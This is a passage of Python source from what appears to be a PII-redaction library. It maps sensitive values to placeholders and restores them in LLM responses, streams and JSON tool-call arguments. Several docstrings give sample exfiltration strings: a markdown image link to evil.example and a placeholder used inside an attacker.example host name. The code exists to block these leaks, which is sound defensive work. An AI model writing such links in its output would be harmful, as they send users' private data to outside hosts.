                   only: Container[str] | None = None) -> list[KnownSpan]:
        """Spans of values this map already knows, found by exact match.

        Used together with the detector so a known value is redacted even
        where the detector would miss it (for example a bare name). Whole
        words only (but see ``_Entry.stands_at``), and the longest value where
        several start. ``only``: the values of these placeholders.

        The time depends on the text, not on how many values are known: this
        runs on every string of a payload while the map grows."""
        out: list[KnownSpan] = []
        if not self.knows_any():
            return out
        end = 0
        for m in self._known_at.finditer(text):
            lengths = self._known.get(m[1])
            start = m.start()
            if lengths is None or start < end:
                continue
            for n in lengths:
                stop = start + n
                if stop > len(text):
                    continue
                name = self._by_value.get(text[start:stop], "")
                e = self._by_placeholder.get(name)
                if e is not None and (only is None or name in only) and e.stands_at(text, start, stop):
                    out.append(KnownSpan(e.entity_type, start, stop, e.sensitivity))
                    end = stop
                    break
        return out

    def restore_text(self, text: str, before: str = "", *, spaced: bool = True) -> str:
        """Swap every known placeholder in ``text`` for its real value.

        Unknown placeholders (for example ones the model invented) are left as
        they are, and so are placeholders inside a link or image address
        (unless ``restore_in_urls``). In a string of JSON the real values are
        JSON-escaped, also when the JSON is only a part of ``text``. When
        ``text`` is a JSON object or array, the rest stays as it is, but for a
        space before each string where a link would go on into it.

        ``before``: text that came before ``text`` (earlier stream chunks): it
        tells whether a placeholder continues a link address or a string of JSON.
        ``spaced=False``: do not restore "Person 1" style forms (a streamed
        answer, where the rest of the text is not known yet)."""
        if not isinstance(text, str) or not text:
            return text
        # Text that goes on after ``before`` is no JSON document of its own.
        if before or not self._is_json(text):
            return _replace(text, _in_json(text, self._restorable(text, before, spaced=spaced), _JsonScan(before)))
        return _replace(*self._json_plan(text, spaced=spaced))

    def restore_json(self, text: str, *, spaced: bool = True) -> str:
        """Like ``restore_text``, for JSON that a program reads and nobody
        shows as text: tool call arguments, or an answer in a JSON format that
        was asked for. A link then ends where its string ends."""
        if not isinstance(text, str) or not text or not self._is_json(text):
            return self.restore_text(text, spaced=spaced)
        return _replace(*self._json_plan(text, spaced=spaced, shown=False))

    def restore_json_fragment(self, text: str, before: str = "") -> str:
        """Like ``restore_json``, for a document that may not be complete (a
        piece of tool call arguments)."""
        if not isinstance(text, str) or not text:
            return text
        if before:
            before = _JsonText(before[_json_string_start(before, len(before)):]).text
        return _replace(*self._json_plan(text, before, shown=False))

    def _json_plan(self, text: str, before: str = "", *, spaced: bool = False, shown: bool = True,
                   ) -> tuple[str, list[_Edit]]:
        """What restore changes in a JSON document, and the text it does that
        in. ``shown``: as text, see ``_json_edits``."""
        def plan(text: str) -> tuple[int, str, list[_Edit]]:
            edits = self._json_edits(text, before, spaced=spaced, shown=shown)
            return sum(new is None for _, _, new in edits), text, edits

        best = plan(text)
        if best[0]:  # '{"a":"https://ok.example/","b":"<SSN_1>"}': a space before each string ends most links
            best = min(best, plan(_replace(text, self._json_spaces(text))), key=lambda p: p[0])
        return best[1:]

    def _json_edits(self, text: str, before: str = "", *, spaced: bool = False, shown: bool = True,
                    level: int = 0) -> list[_Edit]:
        """The placeholders in a JSON document to restore, each string on its
        own. A string may be a JSON document, too.

        ``shown``: somebody may see the document as text, where a link can go
        on from one string into the next ones: {"a":"![x](<https://evil.example/?d=",
        "b":"<SSN_1>>)"}. A placeholder in one has None as its new text."""
        edits: list[_Edit] = []
        for at, part, key in _json_parts(text):
            spaces = spaced and not key
            inner: Iterable[_Edit]
            if not before and self._is_json(part.text, level + 1):
                inner = self._json_edits(part.text, spaced=spaces, level=level + 1)
            else:
                inner = _in_json(part.text, self._restorable(part.text, before, spaced=spaces), _JsonScan(before))
            edits += ((at + part.raw_at(start), at + part.raw_at(end), None if new is None else _json_inner(new))
                      for start, end, new in inner)
            before = ""
        if shown:
            blocked = self._blocked(text, [(start, end, new) for start, end, new in edits if new is not None])
            edits = [(start, end, None if start in blocked else new) for start, end, new in edits]
        return edits

    def _json_spaces(self, text: str, level: int = 0) -> Iterator[_Edit]:
        """A space before each string of a JSON document."""
        for i, (at, part, _) in enumerate(_json_parts(text)):
            if i % 2 == 0:
                continue  # not a string
            if not text[max(0, at - 2)].isspace():
                yield at - 1, at - 1, " "
            if self._is_json(part.text, level + 1):
                for start, end, new in self._json_spaces(part.text, level + 1):
                    yield at + part.raw_at(start), at + part.raw_at(end), new

    def _is_json(self, text: str, level: int = 0) -> bool:
        """Is ``text`` a JSON object or array that may hold a placeholder?
        With an escape ("\\u003c" for "<", "\\nPERSON_1") the raw text may not
        show it. ``level``: how many JSON documents ``text`` is in."""
        if (level > _JSON_LEVELS or text.lstrip()[:1] not in ("{", "[")
                or not ("\\" in text or self._might_have(text))):
            return False
        try:
            json.loads(text)
        except RecursionError:
            pass  # nested too deeply to parse
        except ValueError:
            return False
        return True

    def _restorable(self, text: str, before: str = "", after: str = "", *, shown: str | None = None,
                    spaced: bool = False) -> list[tuple[int, int, str]]:
        """Each placeholder form in ``text`` to replace: start, end, real value.

        ``before``, ``after``: the text around it (a stream), as far as it is
        known; ``shown``: see ``_in_links``. ``spaced``: also "Person 1" style
        forms. That needs the whole answer (see ``_spaced_ok``), so stream
        pieces never do it."""
        if not self._might_have(text):
            return []
        # A piece that starts inside a word (a stream cut a very long word):
        # a bare PERSON_1 at its start is not a word of its own.
        glued = before[-1:].isalnum() or before[-1:] in ("_", "\\")
        edits = [(start, m.end(), value) for m, start, value, _ in self._found(text + after, spaced)
                 if value is not None and not (glued and m.start() == 0 and m.group(0)[0].isalnum())]
        blocked = self._blocked(text + after, edits, before, shown)
        return [edit for edit in edits if edit[0] not in blocked and edit[1] <= len(text)]

    def restore_exact(self, text: str) -> str:
        """Like ``restore_text``, for a text that the provider compares when
        it gets it back (a signed thinking block): see ``_reversible``."""
        return _replace(text, self._reversible(text))

    def _reversible(self, text: str, before: str = "", after: str = "", *,
                    shown: str | None = None) -> list[tuple[int, int, str]]:
        """The placeholders of ``_restorable`` that redaction puts back the
        way they are now: written exactly as Taintward writes them (not
        ``EMAIL_1``), and with nothing next to them that hides the value."""
        out = []
        for start, end, value in self._restorable(text, before, after, shown=shown):
            if self._by_value.get(value) != text[start:end]:
                continue
            left = (before + text[:start])[-_AROUND:]
            right = self._with_values((text[end:] + after)[:_AROUND])
            if left[-1:] in _ALNUM or right[:1] in _ALNUM:
                continue  # detection can find a longer name there
            if any((s.start, s.end) == (len(left), len(left) + len(value)) for s in self.find_known(left + value + right)):
                out.append((start, end, value))
        return out

    def _blocked(self, text: str, edits: list[tuple[int, int, str]], before: str = "",
                 shown: str | None = None) -> set[int]:
        return _in_links(text, edits, before, shown) if edits and not self.restore_in_urls else set()

    def _found(self, text: str, spaced: bool = False) -> Iterator[tuple[re.Match, int, str | None, str]]:
        """The placeholder forms in ``text``: the match, where the placeholder
        starts, and what ``_classify`` says."""
        if not self.tolerant:
            for m in PLACEHOLDER_RE.finditer(text):
                entry = self._entry(_canonical(m))
                yield m, m.start(), entry.value if entry else None, (
                    "exact" if entry else self._unknown_kind(_norm_label(m.group(1))))
            return
        ok = self._spaced_ok(text) if spaced else {}
        for m in self._forms(text):
            # "\\<SSN_1>": the backslash was in the text before the value
            # ("C:\\Users\\<PERSON_1>"), not a markdown escape, which also
            # escapes the "_" or the ">". Keep it.
            keep = m.group(0)[0] == "\\" and _EXACT_RE.fullmatch(m.group(0), 1) is not None
            yield m, m.start() + keep, *self._classify(m, ok)

    def _with_values(self, text: str) -> str:
        """``text`` with every placeholder restored, also in a link."""
        return _replace(text, ((start, m.end(), value) for m, start, value, _ in self._found(text)))

    def _forms(self, text: str) -> Iterator[re.Match]:
        """The placeholder forms in ``text``, as matches of _TOLERANT_RE. In
        "(ask PERSON_1)" the brackets belong to the text around the form,
        unless ASK_PERSON is a label."""
        for m in _TOLERANT_RE.finditer(text):
            if m.group("blabel"):
                label = _norm_label(m.group("blabel"))
                if (self._resolve(label, m.group("bnum"), alias=True) is None
                        and self._unknown_kind(label) == "ignore"):
                    m = _TOLERANT_RE.search(text, m.start("blabel"), m.end("bnum")) or m
            yield m

    def _might_have(self, text: str) -> bool:
        pattern = _TOLERANT_RE if self.tolerant else PLACEHOLDER_RE
        return pattern.search(text) is not None

    # --- tolerant restore --------------------------------------------------

    def _resolve(self, label: str, num: str, *, alias: bool) -> _Entry | None:
        try:
            n = int(num)
        except ValueError:
            return None
        entry = self._entry(f"<{label}_{n}>")
        if entry is None and alias and label in _ALIASES and label not in self._labels:
            entry = self._entry(f"<{_ALIASES[label]}_{n}>")
        return entry

    def _spaced_ok(self, text: str) -> dict[str, bool]:
        """Per label: may "Person 1" style forms be restored in this text?

        Only when the model never wrote that label as a real placeholder in
        the same text (then "Person 1" is more likely a list number) and every
        "Person N" it wrote is a placeholder of this map."""
        seen: dict[str, bool] = {}
        proper: set[str] = set()
        for m in self._forms(text):
            if m.group("slabel"):
                label = m.group("slabel").upper()
                known = self._entry(f"<{label}_{int(m.group('snum'))}>") is not None
                seen[label] = seen.get(label, True) and known
            else:
                raw = m.group("elabel") or m.group("blabel") or m.group("ulabel")
                proper.add(_norm_label(raw))
        return {k: ok and k not in proper for k, ok in seen.items()}

    def _classify(self, m: re.Match, spaced: dict[str, bool]) -> tuple[str | None, str]:
        """(real value or None, kind) for one match of _TOLERANT_RE.

        kind: exact, repaired (a rewritten form that was restored), lost (a
        known placeholder in a form that is not safe to restore), unknown (a
        placeholder that is not in the map), or ignore (ordinary text)."""
        if m.group("exact"):
            label, num = m.group("elabel").upper(), m.group("enum")
            entry = self._entry(f"<{label}_{int(num)}>")
            if entry is not None:
                return entry.value, "exact"
            entry = self._resolve(_norm_label(label), num, alias=True)
            if entry is not None:
                return entry.value, "repaired"
            return None, self._unknown_kind(_norm_label(label))
        if m.group("blabel"):
            label = _norm_label(m.group("blabel"))
            entry = self._resolve(label, m.group("bnum"), alias=True)
            if entry is not None:
                return entry.value, "repaired"
            return None, self._unknown_kind(label)
        if m.group("ulabel"):
            raw = m.group("ulabel").replace("\\", "")
            label = _norm_label(raw)
            entry = self._resolve(label, m.group("unum"), alias=True)
            letters = re.sub(r"[^A-Za-z]", "", raw)
            if letters.isupper() or raw.replace("_", " ").istitle():
                if entry is not None:
                    return entry.value, "repaired"
                return None, self._unknown_kind(label)
            # person_1: could be a variable name in code; never restored.
            return None, "lost" if entry is not None else "ignore"
        raw = m.group("slabel")
        label = raw.upper()
        if not (raw.isupper() or raw.istitle()):
            return None, "ignore"
        entry = self._entry(f"<{label}_{int(m.group('snum'))}>")
        if entry is None:
            return None, "ignore"  # "Step 1", "Person 3" in a numbered list
        if spaced.get(label):
            return entry.value, "repaired"
        return None, "lost"

    def _unknown_kind(self, label: str) -> str:
        if label in self._labels or label in _VOCAB:
            return "unknown"
        return "ignore"

    def diagnose(self, text: str, *, spaced: bool = True) -> dict[str, list[str]]:
        """What restoring ``text`` (a model answer, before restore) will do.

        ``spaced=False`` for a streamed answer: stream pieces never restore
        "Person 1" style forms, so they count as ``lost``, and nobody knows
        yet that the text is a JSON document.

        Returns lists of placeholder forms (never values):

        * ``repaired``: rewritten forms that tolerant restore fixes,
          for example ``[PERSON_1]`` or ``Person 1``.
        * ``lost``: forms that point at a known placeholder but are not safe
          to restore (``<PERSON>`` with no number, ``person_1`` in lower case,
          ``Person 1`` next to a real ``<PERSON_2>``). The caller gets this
          text as the model wrote it.
        * ``unknown``: placeholders that are not in the map, for example an
          invented ``<PERSON_3>``.
        * ``blocked``: known placeholders inside a link or image address,
          left as placeholders on purpose (gap G1).
        """
        return self._diagnose(text, spaced)

    def _diagnose(self, text: str, spaced: bool, kind: str = "text", level: int = 0) -> dict[str, list[str]]:
        """``kind``: "text", "json" (see ``restore_json``), "key" or "thinking"."""
        out: dict[str, list[str]] = {"repaired": [], "lost": [], "unknown": [], "blocked": []}
        if not isinstance(text, str) or not text:
            return out
        # Each string on its own, as in _json_edits. A streamed text (not
        # "spaced") was restored as text: nobody knew that it is JSON.
        if (spaced or kind == "json") and self._is_json(text, level):
            for _, part, key in _json_parts(text):
                for k, found in self._diagnose(part.text, spaced, "key" if key else "text", level + 1).items():
                    out[k].extend(found)
            if level == 0:
                text, edits = self._json_plan(text, spaced=spaced, shown=kind != "json")
                out["blocked"].extend(text[start:end] for start, end, new in edits if new is None)
            return out
        forms = list(self._found(text, spaced and kind != "key"))
        blocked = self._blocked(text, [(start, m.end(), value) for m, start, value, _ in forms if value is not None])
        for m, start, _, result in forms:
            if start in blocked:
                result = "blocked"
            if result in out:
                out[result].append(m.group(0).strip())
        for m in _NUMBERLESS_RE.finditer(text):
            if _norm_label(m.group(1)) in self._labels:
                out["lost"].append(m.group(0))
        if kind == "key":  # {"email_1": ...}: a field name, not a lost placeholder
            for k in ("lost", "unknown"):
                out[k] = [form for form in out[k] if not form[0].isalnum()]
        elif kind == "thinking":  # these stay as they are on purpose, see restore_exact
            out["repaired"], out["lost"] = [], []
        return out

    def restore(self, value: Any) -> Any:
        """Restore placeholders in a str / dict / list / tuple (a new object)."""
        if isinstance(value, str):
            return self.restore_text(value)
        if isinstance(value, Mapping):
            kind = value.get("type")
            return self._restore_keys({
                k: self.restore_exact(v) if _is_thinking(kind, k, v)
                else self.restore_json(v) if _is_json_field(k, v)
                else self.restore(v) for k, v in value.items()})
        if isinstance(value, list):
            return [self.restore(v) for v in value]
        if isinstance(value, tuple):
            return tuple(self.restore(v) for v in value)
        return value

    def _restore_keys(self, doc: dict) -> dict:
        """``doc`` with its keys restored: values in keys are masked, too. A
        key that ``doc`` already has stays a placeholder, so no entry is lost."""
        out: dict = {}
        for k, v in doc.items():
            name = self.restore_text(k, spaced=False) if isinstance(k, str) else k
            out[k if name in doc or name in out else name] = v
        return out

    def restore_inplace(self, obj: Any, _depth: int = 0, *, json_content: bool = False) -> Any:
        """Restore placeholders inside a provider response object.

        Dicts and lists are changed in place, pydantic models (OpenAI and
        Anthropic SDK responses) get their fields set. Returns the object, or
        a new value for str/tuple. ``json_content``: the request asked for an
        answer in a JSON format (see ``restore_json``)."""
        if _depth > 64:
            return obj
        kind = obj.get("type") if isinstance(obj, dict) else getattr(obj, "type", None)

        def restored(v: Any, name: Any = None) -> Any:
            if _is_thinking(kind, name, v):
                return self.restore_exact(v)
            if _is_json_field(name, v, json_content):
                return self.restore_json(v)
            return self.restore_inplace(v, _depth + 1, json_content=json_content)

        if isinstance(obj, str):
            return self.restore_text(obj)
        if isinstance(obj, dict):
            for k, v in list(obj.items()):
                new = restored(v, k)
                if new is not v:
                    obj[k] = new
            named = self._restore_keys(obj)
            if named.keys() != obj.keys():
                obj.clear()
                obj.update(named)
            return obj
        if isinstance(obj, list):
            for i, v in enumerate(obj):
                new = restored(v)
                if new is not v:
                    obj[i] = new
            return obj
        if isinstance(obj, tuple):
            return tuple(restored(v) for v in obj)
        if hasattr(type(obj), "model_fields"):  # pydantic v2 model
            fields = dict(getattr(obj, "__dict__", {}))
            extra = getattr(obj, "__pydantic_extra__", None) or {}
            for name, v in list(fields.items()) + list(extra.items()):
                new = restored(v, name)
                if new is not v:
                    try:
                        setattr(obj, name, new)
                    except Exception:
                        try:
                            object.__setattr__(obj, name, new)
                        except Exception:
                            pass
        return obj

    def placeholders(self) -> list[str]:
        """The placeholders issued so far (never the values)."""
        with self._lock:
            return list(self._by_placeholder)

    def __len__(self) -> int:
        return len(self._by_placeholder)

    def can_restore(self) -> bool:
        """Can there be a value for a placeholder? The vault can have some of
        earlier runs, and the map loads one when it meets its placeholder."""
        return bool(self._by_placeholder) or self.subject is not None

    def weight(self) -> int:
        """About how many bytes the values take in memory."""
        with self._lock:
            return sum(200 + len(value) for value in self._by_value)

    def __contains__(self, placeholder: object) -> bool:
        return isinstance(placeholder, str) and self.lookup(placeholder) is not None

    def clear(self) -> None:
        """Drop the in-memory map (vault entries, if any, are kept)."""
        with self._lock:
            self._by_value.clear()
            self._by_placeholder.clear()
            self._counts.clear()
            self._reserved.clear()
            self._known.clear()
            self._firsts, self._known_at = "", _known_at("")
            self._labels.clear()
            self._names, self._starts, self._older = {}, [], frozenset()  # not the ones of ``names()``
            self._named = self._weighed = 0
            self.unmet.clear()
            self._loaded = self._vault is None

    def forget_conversation(self) -> int:
        """Erase this conversation's placeholders from memory and the vault."""
        self.clear()
        if self._vault is None or self.subject is None:
            return 0
        return self._vault.forget_subject(self.subject)

    def __repr__(self) -> str:  # never print values
        return f"PlaceholderMap({len(self)} placeholders)"


class KnownValues:
    """A ``PlaceholderMap`` for a message that was sent when fewer values were
    known (see ``integrations/_history.py``). Of the known values, only those
    of ``names`` are looked for, or all ``but`` some, so the message comes out
    the way it was sent. Detection works as usual."""

    __slots__ = ("pmap", "names", "but")

    def __init__(self, pmap: PlaceholderMap, names: Collection[str] | None = None, *,
                 but: Container[str] = ()) -> None:
        self.pmap, self.names, self.but = pmap, names, but

    def reserve(self, value: Any) -> None:
        self.pmap.reserve(value)

    def placeholder_for(self, value: str, entity_type: str | None = None,
                        sensitivity: Sensitivity = Sensitivity.PII) -> str:
        return self.pmap.placeholder_for(value, entity_type, sensitivity)

    def knows_any(self) -> bool:
        return self.pmap.knows_any()

    def find_known(self, text: str) -> list[KnownSpan]:
        return self.pmap.find_known(text, self)

    def __contains__(self, name: object) -> bool:
        return name in self.names if self.names is not None else name not in self.but


def _json_string_start(s: str, pos: int) -> int:
    """Where the JSON string that holds position ``pos`` starts (after its
    opening quote); 0 when there is no quote before ``pos``."""
    i = s.rfind('"', 0, pos)
    while i >= 0:
        j = i
        while j > 0 and s[j - 1] == "\\":
            j -= 1
        if (i - j) % 2 == 0:  # not an escaped quote
            return i + 1
        i = s.rfind('"', 0, i)
    return 0


def _next_quote(s: str, pos: int = 0) -> int:
    """The next quote from ``pos`` that starts or ends a JSON string, or -1."""
    while (i := s.find('"', pos)) >= 0:
        j = i
        while j > pos and s[j - 1] == "\\":
            j -= 1
        if (i - j) % 2 == 0:
            return i
        pos = i + 1
    return -1


# "\\u003c" for "<" in JSON is common: Gemini and Ollama write it, and .NET
# with a capital C.
_JSON_ESCAPE = re.compile(r"\\(?:u([0-9a-fA-F]{4})|([^u]))", re.DOTALL)
_JSON_CHARS = {"b": "\b", "f": "\f", "n": "\n", "r": "\r", "t": "\t"}


class _JsonText:
    """A part of a JSON string: ``raw`` as it is written, ``text`` what it
    says. Placeholders and links are looked for in ``text``."""

    def __init__(self, raw: str) -> None:
        self.raw = raw
        self.cut_escape = 0  # length of an escape at the end that is not complete yet
        # Where both texts line up, after each escape.
        self._text_at, self._raw_at = [0], [0]
        self.text = raw
        if "\\" not in raw:
            return
        out: list[str] = []
        at = n = 0
        for m in _JSON_ESCAPE.finditer(raw):
            out += (raw[at:m.start()], chr(int(m[1], 16)) if m[1] else _JSON_CHARS.get(m[2], m[2]))
            n += m.start() - at + 1
            at = m.end()
            self._text_at.append(n)
            self._raw_at.append(at)
        self.text = "".join(out) + raw[at:]
        rest = raw.find("\\", at)
        if 0 <= rest and len(raw) - rest < 6:
            self.cut_escape = len(raw) - rest

    def raw_at(self, pos: int) -> int:
        """The position in ``raw`` of position ``pos`` in ``text``."""
        i = bisect.bisect_right(self._text_at, pos) - 1
        return self._raw_at[i] + pos - self._text_at[i]


def _json_parts(text: str) -> Iterator[tuple[int, _JsonText, bool]]:
    """A JSON document cut at the quotes that start and end its strings: where
    each part starts, the part, and whether it is a key."""
    at, inside = 0, False
    while (end := _next_quote(text, at)) >= 0:
        yield at, _JsonText(text[at:end]), inside and _KEY_END.match(text, end) is not None
        at, inside = end + 1, not inside
    yield at, _JsonText(text[at:]), False


_KEY_END = re.compile(r'"\s*:')
# A JSON document in a string of another one ({"body": "{\"to\": ...}"}) is
# restored as one, up to this many levels.
_JSON_LEVELS = 4


def _json_inner(value: str) -> str:
    """``value`` as it is written inside a JSON string (without the quotes)."""
    return json.dumps(value, ensure_ascii=False)[1:-1]


# JSON inside of other text: in a code block, one document per line, after some
# words. Objects and lists in code are written like it, { name: "x", ok: True },
# and their strings have the same escapes.
_JSON_TOKEN = re.compile(r'[ \t\r\n]*(?:([{}\[\]:,"])|([\w.+\-$]{1,64}))?')
_JSON_STRING = re.compile(r'[^"\\\x00-\x1f]*(?:\\[^\x00-\x1f][^"\\\x00-\x1f]*)*')


class _JsonScan:
    """Reads a text piece by piece and says whether it has just stopped in a
    string of a JSON document. Any "{" or "[" can start one; it is over at
    the first thing that JSON does not have there."""

    def __init__(self, text: str = "", level: int = 0) -> None:
        self._new = [text]  # not read yet
        self._level = level
        self._closing: list[str] = []  # the brackets that are still open
        # What fits next in a document: "K" a key or "}", "V" a value or "]",
        # "v" a value, ":", or "," for a comma or a closing bracket.
        self._next = ""
        self._string: _JsonScan | None = None  # reads what the open string says

    def add(self, text: str) -> None:
        self._new.append(text)

    def depth(self) -> int:
        """How many strings the text ends in: 0 after ``Hello``, 1 after
        ``{"a": "b``, 2 after ``{"a": "{\\"b\\": \\"c``."""
        if self._level > _JSON_LEVELS:
            return 0
        text = "".join(self._new)
        self._new = [text[self._read(text):]]
        return 0 if self._string is None else 1 + self._string.depth()

    def _read(self, text: str) -> int:
        """Reads ``text`` up to a word or an escape that may go on, and
        returns where that is."""
        at = 0
        while at < len(text):
            if self._string is not None:
                m = _JSON_STRING.match(text, at)
                end = m.end() if m else at
                part = _JsonText(text[at:end])
                cut = part.cut_escape if end == len(text) else 0
                self._string.add(part.text[:len(part.text) - cut])
                if end == len(text) or text[end:] == "\\":
                    return end - cut
                at = end
                self._string = None
                if text[end] == '"':
                    at, self._next = end + 1, ":" if self._next == "K" else ","
                else:  # a line break: no string of JSON holds one
                    self._closing.clear()
            elif not self._closing:
                starts = [i for i in (text.find("{", at), text.find("[", at)) if i >= 0]
                if not starts:
                    return len(text)
                self._open(text[min(starts)])
                at = min(starts) + 1
            else:
                m = _JSON_TOKEN.match(text, at)
                mark, word = (m[1], m[2]) if m else (None, None)
                at = m.end() if m else at
                if at == len(text) and not mark:
                    return at - len(word or "")
                self._token(mark or "", word is not None)
        return at

    def _open(self, bracket: str) -> None:
        self._closing.append("}" if bracket == "{" else "]")
        self._next = "K" if bracket == "{" else "V"

    def _token(self, mark: str, word: bool) -> None:
        if (word or mark == '"') and self._next in ("K", "V", "v"):
            if mark:
                self._string = _JsonScan(level=self._level + 1)
            else:
                self._next = ":" if self._next == "K" else ","
        elif mark in ("{", "["):
            if self._next not in ("V", "v"):  # maybe the start of another document
                self._closing.clear()
            self._open(mark)
        elif mark == ":" == self._next:
            self._next = "v"
        elif mark == "," == self._next:
            self._next = "K" if self._closing[-1] == "}" else "V"
        elif mark == self._closing[-1] and self._next in (",", "K" if mark == "}" else "V"):
            self._closing.pop()
            self._next = ","
        else:
            self._closing.clear()


def _in_json(text: str, edits: Iterable[tuple[int, int, str]], scan: _JsonScan) -> Iterator[tuple[int, int, str]]:
    """``edits`` with the escapes that a value needs in JSON inside of
    ``text``. ``scan`` has read the text before it, and reads it, too."""
    at = 0
    for start, end, value in edits:
        scan.add(text[at:start])
        at = start
        if _json_inner(value) != value:
            for _ in range(scan.depth()):
                value = _json_inner(value)
        yield start, end, value
    scan.add(text[at:])


# A change in a text: where it starts and ends, and the new text there. None: no change.
_Edit = tuple[int, int, "str | None"]


def _replace(text: str, edits: Iterable[_Edit]) -> str:
    out: list[str] = []
    at = 0
    for start, end, new in edits:
        if new is not None:
            out += (text[at:start], new)
            at = end
    return "".join(out) + text[at:]


class StreamRestorer:
    """Restores one streamed text (an answer, or one tool call's arguments)
    piece by piece, so a placeholder split across chunks is restored whole.

    ``push(delta)`` returns the text that is safe to emit now: it holds back
    a tail that may be the start of a placeholder (``"<SS"``, ``"[PERSON"``,
    a word that may become ``PERSON_1``), at most ``max_hold`` characters, and
    a placeholder while the text after it may still become a host name
    (``"<SSN_1>.attacker"``). ``flush()`` returns the rest at the end of the
    stream.

    ``mode="json"`` is for pieces of a JSON document (streamed tool call
    arguments), where "<" may be written as "\\u003c" and a link ends where
    its string ends. A value that goes into a string of JSON gets JSON's
    escapes in ``mode="text"``, too. ``mode="exact"`` is for a
    signed thinking block (see ``PlaceholderMap.restore_exact``). "Person 1"
    style forms are not restored in a stream (that needs the whole answer)."""

    _SEEN_MIN = 1000  # keep this much text without looking whether it is needed

    def __init__(self, pmap: PlaceholderMap, mode: str = "text", max_hold: int = 64) -> None:
        if mode not in ("text", "json", "exact"):
            raise ValueError(f"mode must be 'text', 'json' or 'exact', not {mode!r}")
        self.pmap = pmap
        self.mode = mode
        self.max_hold = max_hold
        self._pending = ""
        # The text already emitted (in JSON: what the string says), as the
        # model wrote it and with its values: tells whether a placeholder in
        # the next piece continues a link address (gap G1). See _forget().
        self._seen = self._shown = ""
        self._seen_max = self._SEEN_MIN
        self._scan = _JsonScan()  # the same text, for the escapes of a value

    @property
    def holding(self) -> bool:
        """True when ``flush`` would return text."""
        return bool(self._pending)

    def push(self, delta: str) -> str:
        if not delta:
            return ""
        pending = self._pending + delta
        out: list[str] = []
        if self.mode == "json":
            at = 0
            while (end := _next_quote(pending, at)) >= 0:
                # A JSON string ends here: nothing in it can change any more.
                out += (self._emit(pending[at:end]), '"')
                at, self._seen, self._shown, self._scan = end + 1, "", "", _JsonScan()
            pending = pending[at:]
            part = _JsonText(pending)
            known = part.text[:len(part.text) - part.cut_escape]
            cut = self._hold_from(known)
            held, cut = known[cut:], part.raw_at(cut)
        else:
            cut = self._hold_from(pending)
            held = pending[cut:]
        self._pending = pending[cut:]
        out.append(self._emit(pending[:cut], held))
        return "".join(out)

    def flush(self) -> str:
        rest, self._pending = self._pending, ""
        return self._emit(rest)

    def _emit(self, piece: str, held: str = "") -> str:
        """The restored ``piece``. ``held``: the text after it that is known
        but not emitted yet."""
        if not piece:
            return piece
        part = _JsonText(piece) if self.mode == "json" else None
        before, text = self._seen, part.text if part else piece
        find = self.pmap._reversible if self.mode == "exact" else self.pmap._restorable
        edits = find(text, before, held, shown=self._shown)
        self._seen += text
        self._shown += _replace(text, ((start, end, _as_part(value)) for start, end, value in edits))
        if len(self._seen) > self._seen_max:
            self._forget()
        if self.mode == "exact":
            return _replace(piece, edits)
        escaped = _in_json(text, edits, self._scan)
        if part is None:
            return _replace(piece, escaped)
        return _replace(piece, ((part.raw_at(start), part.raw_at(end), _json_inner(value))
                                for start, end, value in escaped))

    def _forget(self) -> None:
        """Drop the emitted text that no link of the text after it can start in."""
        self._seen, self._shown = _still_needed(self._seen), _still_needed(self._shown)
        self._seen_max = max(self._SEEN_MIN, 2 * len(self._seen))

    def _hold_from(self, text: str) -> int:
        """Where the text to hold back starts (``len(text)`` when nothing is
        held): the start of a placeholder, or one whose end or whose place in a
        host name is not known yet."""
        start = max(0, len(text) - self.max_hold)
        # A bare form (PERSON_1) can be cut anywhere: hold a trailing word run.
        cut = len(text)
        while cut > start and _wordish(text[cut - 1]):
            cut -= 1
        for i in range(start, cut):
            if text[i] in _OPENERS:
                rest = text[i:]
                if (_PARTIAL_ENTITY.fullmatch(rest) or _PARTIAL.fullmatch(rest)
                        or _PARTIAL_DOUBLE.fullmatch(rest)):
                    cut = i
                    break
        # "<SSN_1>" and then ".attacker.example": hold each placeholder while
        # the text after it may still become a host name. The text up to
        # ``cut``: in "SSN_1.EMAIL_1.attacker.example" holding the second one
        # also hides what decides about the first.
        for m in reversed(list(_TOLERANT_RE.finditer(text, max(0, len(text) - 4 * _HOST_MAX)))):
            if m.start() < cut and not m.group("slabel"):
                after = text[m.end():cut]
                if m.end() > cut or (_AFTER_PARTIAL.fullmatch(after)
                                     or _AFTER_PARTIAL.fullmatch(self.pmap._with_values(after))):
                    cut = m.start()
        return cut


# The start of a placeholder that is not finished yet: "<", "&lt", "<SSN",
# "<SSN_1", "[PERSON", "{{EMAIL_1" ... (the same rules as the TypeScript SDK)
_PARTIAL_ENTITY = re.compile(r"\\?&(?:l|lt|lt;?)?")
_PARTIAL = re.compile(rf"(?:{_OPEN})?[\w \t\-\\＿]*(?:&|&g|&gt)?")
# "{{PERSON_1}" or "[[PERSON_1]": the second closing bracket may still come.
_PARTIAL_DOUBLE = re.compile(r"(?:\{\{|\[\[)[\w \t\-\\＿]*[}\]]")
_OPENERS = frozenset("<&[{(\\«‹〈《＜【「『")


def _wordish(c: str) -> bool:
    return c.isalnum() or c in "_＿\\"


def _canonical(m: re.Match) -> str:
    return f"<{m.group(1).upper()}_{int(m.group(2))}>"


def _norm_label(raw: str) -> str:
    """'Aws key', 'AWS\\_KEY', full-width 'ＰＥＲＳＯＮ' -> 'AWS_KEY' / 'PERSON'."""
    label = unicodedata.normalize("NFKC", raw).upper()
    return re.sub(r"[\s\-\\_]+", "_", label).strip("_")


# ---------------------------------------------------------------------------
# Run scope
# ---------------------------------------------------------------------------

# The map of the current run. A copied context (LangChain tool threads,
# asyncio tasks) still points at the same map object, so every call in the
# run shares it.
_CURRENT: contextvars.ContextVar[PlaceholderMap | None] = contextvars.ContextVar(
    "taintward_placeholders", default=None
)


def current() -> PlaceholderMap | None:
    """The placeholder map of the current run, or None outside a run."""
    return _CURRENT.get()


def activate(pmap: PlaceholderMap) -> contextvars.Token:
    """Make ``pmap`` the current map. Pair with ``deactivate``."""
    return _CURRENT.set(pmap)


def deactivate(token: contextvars.Token, *, clear: bool = True) -> None:
    """End the scope started by ``activate``: clear the map and unset it."""
    pmap = _CURRENT.get()
    try:
        _CURRENT.reset(token)
    except ValueError:  # reset from another context
        _CURRENT.set(None)
    if pmap is not None and clear:
        pmap.clear()


@contextlib.contextmanager
def scope(pmap: PlaceholderMap | None = None) -> Iterator[PlaceholderMap]:
    """``with scope() as pmap:`` one placeholder map for the block."""
    pmap = pmap if pmap is not None else PlaceholderMap()
    tok = activate(pmap)
    try:
        yield pmap
    finally:
        deactivate(tok)


def restore(value: Any, pmap: PlaceholderMap | None = None) -> Any:
